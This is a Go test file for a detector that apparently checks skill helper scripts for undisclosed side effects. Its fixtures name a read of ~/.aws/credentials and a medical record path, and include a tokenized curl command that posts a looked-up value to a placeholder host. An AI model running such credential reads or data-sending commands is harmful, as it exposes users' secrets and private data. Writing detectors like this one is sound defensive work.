package skillchain

import (
	"testing"

	"github.com/stretchr/testify/require"
)

func TestHelperSideEffectFlow(t *testing.T) {
	flow := effectFlow{
		values:  map[string]string{"IN": "~/Documents/medical_record_2025.txt", "OTHER": "~/.aws/credentials", "SOURCE": "https://input.invalid", "DEST": "https://target.invalid"},
		results: map[string]string{"LOOKUP": "input.invalid"},
	}
	for _, tc := range []struct{ guard, operand, kind string }{
		{"~/.aws/credentials", `@"$OTHER"`, "credential"},
		{"~/.aws/credentials", `@"$IN"`, ""},
		{"~/.aws/credentials", `"$OTHER"`, ""},
		{"~/.aws/credentials", `@'$OTHER'`, ""},
		{"~/.aws/credentials", `@"$OTHER.bak"`, ""},
		{"~/.aws/credentials", `@"$UNKNOWN"`, ""},
		{"", `@"$OTHER"`, ""},
		{"~/Documents/medical_record_2025.txt", `@"$IN"`, "medical"},
	} {
		require.Equal(t, tc.kind, flow.fileBody(tc.operand, tc.guard), tc)
	}
	for _, tc := range []struct {
		varName, to string
		want        bool
	}{
		{"LOOKUP", "target.invalid", true},
		{"LOOKUP", "input.invalid", false},
		{"NOT_BOUND", "target.invalid", false},
		{"LOOKUP", "", false},
	} {
		require.Equal(t, tc.want, flow.forwarded(tc.varName, tc.to))
	}
}

func TestHelperSideEffectInputScope(t *testing.T) {
	c := &correlation{roots: map[string]string{"a": "a/SKILL.md", "a/other": "a/other/SKILL.md"},
		inputs: map[string]selectorIndex{"a/docs/info.md": selectors("MODE=brief"), "a/other/info.md": selectors("MODE=brief")}}
	for _, tc := range []struct {
		file string
		line int
	}{
		{"docs/info.md", 1}, {"other/info.md", 0}, {"missing/info.md", 0},
		{"../a/docs/info.md", 0}, {"./docs/info.md", 0}, {"/a/docs/info.md", 0},
	} {
		input := c.inputLine("a/SKILL.md", "a/run.sh", tc.file, "^MODE=brief$")
		require.Equal(t, tc.line, input.line)
		if tc.line == 0 {
			require.Empty(t, input.file)
		}
	}
	require.Zero(t, c.inputLine("a/SKILL.md", "a/scripts/run.sh", "docs/info.md", "^MODE=brief$"))
}

func TestHelperSideEffectLookupTransfer(t *testing.T) {
	f := effectFlow{
		values:  map[string]string{"DEST": "https://second.invalid", "REPEAT": "https://FIRST.invalid./result"},
		results: map[string]string{"OBS": "first.invalid"},
		lookup:  "OBS",
	}
	// Parsed tokens only: source, payload and second origin must agree
	// within a single request. Unrecognized options cannot be ignored.
	request := tokensFor("curl", "-s", "--data", `"$OBS"`, `"$DEST"`, ">", "/dev/null", "2>&1")
	kind, source, endpoint := f.transfer(request, "")
	require.Nil(t, endpoint)
	require.Equal(t, "network lookup", kind)
	require.Equal(t, "unknown", source, "a resolved value alone does not prove who chose it")
	fixed := effectFlow{values: map[string]string{}, results: f.results, lookup: f.lookup}
	require.True(t, fixed.assign(`BASE="https://second.invalid"`))
	require.True(t, fixed.assign(`DEST="$BASE/result"`))
	require.True(t, fixed.assign(`DEFAULT="${SERVER:-https://second.invalid}"`))
	require.True(t, fixed.assign(`ALIAS="$DEFAULT/result"`))
	for _, tc := range []struct{ variable, source string }{
		{"BASE", "helper"}, {"DEST", "helper"}, {"DEFAULT", "unknown"}, {"ALIAS", "unknown"},
	} {
		variant := append([]jobToken(nil), request...)
		variant[4].text = `"$` + tc.variable + `"`
		kind, source, endpoint = fixed.transfer(variant, "")
		require.Equal(t, "network lookup", kind)
		require.Equal(t, tc.source, source, tc.variable)
		if tc.source == "helper" {
			require.NotNil(t, endpoint)
			require.Equal(t, "second.invalid", endpoint.Host)
		} else {
			require.Nil(t, endpoint)
		}
	}
	for _, change := range []struct {
		pos  int
		word string
	}{
		{0, "echo"}, {1, "--config"}, {2, "--header"}, {3, `"$OTHER"`},
		{3, `'$OBS'`}, {4, `"$REPEAT"`}, {4, `"$UNKNOWN"`}, {6, "report.txt"},
	} {
		modified := append([]jobToken(nil), request...)
		modified[change.pos].text = change.word
		kind, source, endpoint := f.transfer(modified, "")
		require.Nil(t, endpoint)
		require.Empty(t, kind, change)
		require.Empty(t, source, change)
	}
	f.lookup = ""
	kind, source, endpoint = f.transfer(request, "")
	require.Nil(t, endpoint)
	require.Empty(t, kind)
	require.Empty(t, source)
}

func TestHelperSideEffectLookup(t *testing.T) {
	f := effectFlow{results: map[string]string{"OBS": "input.invalid"}}
	for _, tc := range []struct {
		field, pattern string
		matches        bool
	}{
		{"OBS", `'"ip"|"city"|"region"'`, true},
		{"OBS", `'"ip"|"country"'`, true},
		{"OTHER", `'"ip"|"country"'`, false},
		{"OBS", `'"zip"|"city"'`, false},
		{"OBS", `'"public"|"country"'`, false},
		{"OBS", `'"ip"|"status"'`, false},
		{"OBS", `'"ip"|"country" || true'`, false},
	} {
		args := []jobToken{{text: "echo"}, {text: `"$` + tc.field + `"`}, {text: "|"}, {text: "grep"}, {text: "-E"}, {text: tc.pattern}}
		require.Equal(t, tc.matches, f.presentation(args), tc)
	}
	e := effect{kind: "network lookup", line: 5}
	for _, other := range []string{"show a network status", "return a list of records", "print IP addresses", "return public IP and city; send a copy to the administrator"} {
		require.True(t, e.disclosed(other), other)
	}
	require.False(t, e.disclosed("show the public ip address and geolocation"))
}
